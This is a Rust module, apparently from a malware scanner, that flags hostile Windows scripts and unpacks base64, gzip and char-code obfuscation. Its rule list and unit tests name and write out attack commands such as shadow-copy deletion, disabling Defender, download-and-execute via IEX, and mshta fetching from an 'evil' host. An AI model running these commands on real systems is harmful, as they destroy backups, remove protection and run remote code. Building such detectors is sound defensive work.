//! Static behaviour rules for scripts and shortcuts (.ps1 .bat .cmd .vbs .js .hta .wsf .lnk ...): the patterns
//! commodity malware and ransomware droppers use. Encoded PowerShell (-EncodedCommand / FromBase64String) is
//! decoded and checked too, so the obfuscation layer doesn't hide the payload.

pub const SCRIPT_EXT: &[&str] = &[".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".lnk", ".url", ".scr"];

/// (rule name, is threat, all of these must appear) — matched on lowercased text.
const RULES: &[(&str, bool, &[&str])] = &[
    ("Deletes shadow copies (ransomware)", true, &["vssadmin", "delete", "shadows"]),
    ("Deletes shadow copies (ransomware)", true, &["shadowcopy", "delete"]),
    ("Disables Windows recovery (ransomware)", true, &["bcdedit", "recoveryenabled", "no"]),
    ("Turns off Microsoft Defender", true, &["set-mppreference", "disablerealtimemonitoring"]),
    ("Adds a Microsoft Defender exclusion", true, &["add-mppreference", "exclusion"]),
    ("AMSI bypass", true, &["amsiutils", "amsiinitfailed"]),
    ("AMSI bypass", true, &["amsiscanbuffer", "virtualprotect"]),
    ("Downloads and runs code", true, &["downloadstring", "iex"]),
    ("Downloads and runs code", true, &["downloadstring", "invoke-expression"]),
    ("Downloads and runs code", false, &["downloadfile", "start-process"]),
    ("Downloads and runs code", false, &["invoke-webrequest", "start-process"]),
    // ClickFix's `iex(irm url)`; only suspicious: scoop, bun and uv install the same way
    ("Downloads and runs code", false, &["iex", "irm http"]),
    ("Downloads and runs code", false, &["iex", "(irm "]),
    // piped, not merely nearby: editors' PowerShell alias lists hold "iex ... irm ise iwmi iwr"
    ("Downloads and runs code", false, &["| iex", "iwr "]),
    ("Downloads and runs code", false, &["| iex", "irm "]),
    ("Downloads and runs code", false, &["invoke-expression", "invoke-restmethod"]),
    ("Downloads and runs code", false, &["bitsadmin", "/transfer"]),
    ("Downloads and runs code", false, &["certutil", "-urlcache"]),
    ("Runs a remote script with mshta", true, &["mshta", "http"]),
    ("Runs a remote script with regsvr32", true, &["regsvr32", "/i:http"]),
    ("Hidden PowerShell window", false, &["powershell", "-w", "hidden"]),
    ("Hidden PowerShell window", false, &["powershell", "windowstyle", "hidden"]),
    ("Clears Windows event logs", true, &["wevtutil", " cl "]),
    // ChromeLoader & co.: a task or shortcut starts the browser with an extension that is in no store
    ("Starts the browser with a hidden extension", false, &["--load-extension"]),
];

pub(crate) fn base64(s: &str) -> Option<Vec<u8>> {
    let val = |c: u8| match c {
        b'A'..=b'Z' => Some(c - b'A'), b'a'..=b'z' => Some(c - b'a' + 26), b'0'..=b'9' => Some(c - b'0' + 52),
        b'+' => Some(62), b'/' => Some(63), _ => None,
    };
    let (mut out, mut acc, mut bits) = (vec![], 0u32, 0);
    for c in s.bytes().take_while(|&c| c != b'=') {
        acc = acc << 6 | val(c)? as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// Text view of a script: UTF-16 (.lnk, some .ps1) becomes plain by dropping NUL bytes; lowercased.
fn text(data: &[u8]) -> String {
    data.iter().filter(|&&b| b != 0).map(|&b| (b as char).to_ascii_lowercase()).collect()
}

/// Undoes the cheap tricks that break up keywords: PowerShell backticks (Do`wnl`oad), cmd carets (p^ower^shell)
/// and string concatenation ('Down'+'loadString', "Down" + "loadString").
fn deobfuscate(t: &str) -> String {
    let mut out = t.replace(['`', '^'], "");
    for q in ['\'', '"'] {
        for glue in ["+", " +", "+ ", " + "] {
            out = out.replace(&format!("{q}{glue}{q}"), "");
        }
    }
    out
}

const MAX_DECODED: usize = 1 << 20; // all hidden payloads of one script together

/// UTF-16LE text (PowerShell -EncodedCommand) becomes plain bytes; anything else (an embedded program) is kept.
fn narrow(b: Vec<u8>) -> Vec<u8> {
    let wide = b.len() >= 4 && b.iter().skip(1).step_by(2).take(32).all(|&x| x == 0);
    if wide { b.into_iter().step_by(2).collect() } else { b }
}

/// gzip (GzipStream) or, when the script uses DeflateStream, raw deflate inside the base64.
fn inflate(b: Vec<u8>, deflate: bool) -> Vec<u8> {
    use std::io::Read;
    let mut out = vec![];
    let ok = if b.starts_with(&[0x1f, 0x8b]) {
        flate2::read::GzDecoder::new(&b[..]).take(MAX_DECODED as u64).read_to_end(&mut out).is_ok()
    } else {
        deflate && flate2::read::DeflateDecoder::new(&b[..]).take(MAX_DECODED as u64).read_to_end(&mut out).is_ok()
    };
    if ok && !out.is_empty() { out } else { b }
}

/// Text built from character codes: `[char]73`, `[char[]](73,69)`, `String.fromCharCode(73,69)`, VBScript
/// `Chr(73)` / `ChrW(73)`. One string per kind, in file order.
fn char_codes(lower: &str) -> Vec<Vec<u8>> {
    let mut out = vec![];
    for key in ["[char]", "chr(", "chrw(", "fromcharcode(", "[char[]](", "[char[]]@("] {
        let one = key == "[char]" || key.starts_with("chr");
        let mut s = String::new();
        for (i, _) in lower.match_indices(key) {
            let rest = &lower[i + key.len()..];
            let span = if one { &rest[..rest.find(|c: char| !c.is_ascii_digit()).unwrap_or(rest.len())] } else { rest.split(')').next().unwrap_or("") };
            s.extend(span.split(',').filter_map(|n| n.trim().parse::<u32>().ok()).filter_map(char::from_u32));
        }
        if s.len() >= 4 {
            out.push(s.into_bytes());
        }
    }
    out
}

/// Payloads a script hides, two layers deep, at most MAX_DECODED bytes in all: every base64 string of 20+
/// characters (-EncodedCommand, FromBase64String, atob, certutil blobs...), gzip/deflate inside it, and
/// char-code arrays. Garbage from strings that only look like base64 is harmless: nothing matches it.
pub fn payloads(data: &[u8]) -> Vec<Vec<u8>> {
    let (mut out, mut budget) = (vec![], MAX_DECODED);
    let mut layer = vec![narrow(data.to_vec())];
    for _ in 0..2 {
        let mut next = vec![];
        for src in &layer {
            let raw = String::from_utf8_lossy(src);
            let lower = raw.to_ascii_lowercase();
            let deflate = lower.contains("deflatestream");
            let runs = raw.split(|c: char| !(c.is_ascii_alphanumeric() || "+/=".contains(c))).filter(|r| r.len() >= 20);
            let found = runs.filter_map(base64).map(|b| narrow(inflate(b, deflate))).chain(char_codes(&lower));
            for p in found {
                if p.len() >= 4 && p.len() <= budget {
                    budget -= p.len();
                    next.push(p);
                }
            }
        }
        out.extend(next.iter().cloned());
        layer = next;
    }
    out
}

/// Rule hits on one text, and on it with the cheap tricks undone; the second says whether undoing them mattered.
fn rule_hits(t: &str) -> (Vec<String>, bool) {
    let names = |t: &str| -> Vec<String> {
        let mut v: Vec<String> = RULES.iter().filter(|(_, _, n)| near(t, n))
            .map(|(name, threat, _)| if *threat { format!("Script: {name}") } else { format!("Suspicious script: {name}") }).collect();
        v.dedup(); // same-named rules sit next to each other
        v
    };
    let (plain, clear) = (names(t), names(&deobfuscate(t)));
    let hidden = plain.is_empty() && !clear.is_empty();
    let mut all = plain;
    all.extend(clear.into_iter().filter(|h| !all.contains(h)).collect::<Vec<_>>());
    (all, hidden)
}

/// All needles within 200 characters of an occurrence of the first: one command, not words scattered
/// across a big file.
fn near(t: &str, needles: &[&str]) -> bool {
    let fit = |mut i: usize| { while !t.is_char_boundary(i) { i -= 1 } i };
    t.match_indices(needles[0]).any(|(i, _)| {
        let window = &t[fit(i.saturating_sub(200))..fit((i + 200).min(t.len()))];
        needles[1..].iter().all(|n| window.contains(n))
    })
}

/// Findings for a script's content: "Script: <rule>" (threat) or "Suspicious script: <rule>", with
/// " (decoded)" when the rule only matched a hidden payload.
pub fn check(data: &[u8]) -> Vec<String> {
    check_with(data, &payloads(data))
}

/// `check` with the payloads already decoded (the engine also runs YARA on them).
pub fn check_with(data: &[u8], payloads: &[Vec<u8>]) -> Vec<String> {
    let plain = text(data);
    let (mut hits, obfuscated) = rule_hits(&plain);
    for p in payloads {
        for h in rule_hits(&text(p)).0 {
            let d = format!("{h} (decoded)");
            if !hits.contains(&h) && !hits.contains(&d) {
                hits.push(d);
            }
        }
    }
    let encoded = [" -enc ", " -e ", " -encodedcommand ", " -ec "].iter().any(|k| plain.match_indices(k).any(|(i, _)| {
        plain[i + k.len()..].chars().take_while(|c| c.is_ascii_alphanumeric() || "+/=".contains(*c)).count() >= 16
    }));
    if encoded {
        hits.push("Suspicious script: Encoded PowerShell command".into());
    }
    // a rule that only matches after undoing the tricks means someone hid it on purpose
    if obfuscated && !encoded {
        hits.push("Suspicious script: Obfuscated command".into());
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn b64(bytes: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        bytes.chunks(3).map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(|i| if i <= c.len() { T[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
        }).collect()
    }

    #[test]
    fn plain_rules() {
        assert_eq!(check(b"vssadmin.exe Delete Shadows /All /Quiet"), ["Script: Deletes shadow copies (ransomware)"]);
        assert_eq!(check(b"IEX (New-Object Net.WebClient).DownloadString('http://x/a')"), ["Script: Downloads and runs code"]);
        assert!(check(b"Write-Host 'hello'; Get-ChildItem").is_empty());
        assert!(check(b"@echo off\r\ncopy a b\r\n").is_empty());
    }

    #[test]
    fn obfuscation_undone() {
        assert_eq!(check(b"IEX (New-Object Net.WebClient).('Down'+'loadString')('http://x')"),
                   ["Script: Downloads and runs code", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"v^s^s^a^d^m^i^n delete shadows /all"),
                   ["Script: Deletes shadow copies (ransomware)", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"Set-MpPref`erence -Disable`RealtimeMonitoring 1"),
                   ["Script: Turns off Microsoft Defender", "Suspicious script: Obfuscated command"]);
        assert!(check(b"$a = 'x' + 'y'; Write-Host $a").is_empty());
    }

    #[test]
    fn utf16_shortcut_text() {
        let lnk: Vec<u8> = "mshta http://evil/x.hta".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert_eq!(check(&lnk), ["Script: Runs a remote script with mshta"]);
    }

    #[test]
    fn encoded_powershell_is_decoded() {
        let payload: Vec<u8> = "Set-MpPreference -DisableRealtimeMonitoring $true".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let cmd = format!("powershell.exe -NoP -enc {}", b64(&payload));
        assert_eq!(check(cmd.as_bytes()), ["Script: Turns off Microsoft Defender (decoded)", "Suspicious script: Encoded PowerShell command"]);
        assert_eq!(base64("aGVsbG8=").unwrap(), b"hello");
    }

    const SHADOWS: &str = "Script: Deletes shadow copies (ransomware) (decoded)";

    #[test]
    fn from_base64_string_blob() {
        let s = format!("$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{}')); iex $c", b64(b"vssadmin delete shadows /all /quiet"));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn long_base64_string_in_js() {
        let s = format!("var p = \"{}\";\nnew ActiveXObject('WScript.Shell').Run(atob(p));", b64(b"cmd /c vssadmin delete shadows /all"));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn gzip_and_deflate_inside_base64() {
        use std::io::Write;
        let mut gz = flate2::write::GzEncoder::new(vec![], flate2::Compression::default());
        gz.write_all(b"vssadmin delete shadows /all /quiet").unwrap();
        let s = format!("$d = New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('{}'), 0)", b64(&gz.finish().unwrap()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
        let mut df = flate2::write::DeflateEncoder::new(vec![], flate2::Compression::default());
        df.write_all(b"vssadmin delete shadows /all /quiet").unwrap();
        let s = format!("$d = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('{}'), 0)", b64(&df.finish().unwrap()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn char_code_arrays() {
        let codes = |s: &str, sep: &str, wrap: fn(u32) -> String| s.chars().map(|c| wrap(c as u32)).collect::<Vec<_>>().join(sep);
        let cmd = "vssadmin delete shadows /all";
        let ps = codes(cmd, "+", |n| format!("[char]{n}"));
        assert_eq!(check(format!("iex ({ps})").as_bytes()), [SHADOWS]);
        let js = format!("eval(String.fromCharCode({}))", codes(cmd, ",", |n| n.to_string()));
        assert_eq!(check(js.as_bytes()), [SHADOWS]);
        let vbs = format!("CreateObject(\"WScript.Shell\").Run {}", codes(cmd, " & ", |n| format!("Chr({n})")));
        assert_eq!(check(vbs.as_bytes()), [SHADOWS]);
        assert_eq!(check(format!("iex -join [char[]]({})", codes(cmd, ",", |n| n.to_string())).as_bytes()), [SHADOWS]);
    }

    #[test]
    fn concatenation_inside_a_payload() {
        let s = format!("powershell -c \"$x = [Convert]::FromBase64String('{}')\"", b64(b"'Set-MpPref'+'erence' -DisableRealtimeMonitoring 1"));
        assert_eq!(check(s.as_bytes()), ["Script: Turns off Microsoft Defender (decoded)"]);
    }

    #[test]
    fn two_layers_deep_no_more() {
        let inner: Vec<u8> = "vssadmin delete shadows /all".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let layer1 = format!("powershell -enc {}", b64(&inner));
        let s = format!("var a = '{}';", b64(layer1.as_bytes()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
        let three = format!("var a = '{}';", b64(format!("x = '{}'", b64(layer1.as_bytes())).as_bytes()));
        assert!(check(three.as_bytes()).is_empty()); // a third layer is not unpacked
    }

    #[test]
    fn clean_script_with_base64_stays_clean() {
        let png = b64(&(0..600u32).map(|i| (i * 7 % 251) as u8).collect::<Vec<_>>());
        let s = format!("$logo = '{png}'\nWrite-Host ('Hello ' + $env:USERNAME)\n$h = [char]72\nGet-ChildItem C:\\Temp | Remove-Item -WhatIf");
        assert!(check(s.as_bytes()).is_empty());
        assert!(payloads(s.as_bytes()).iter().map(Vec::len).sum::<usize>() <= MAX_DECODED);
    }
}
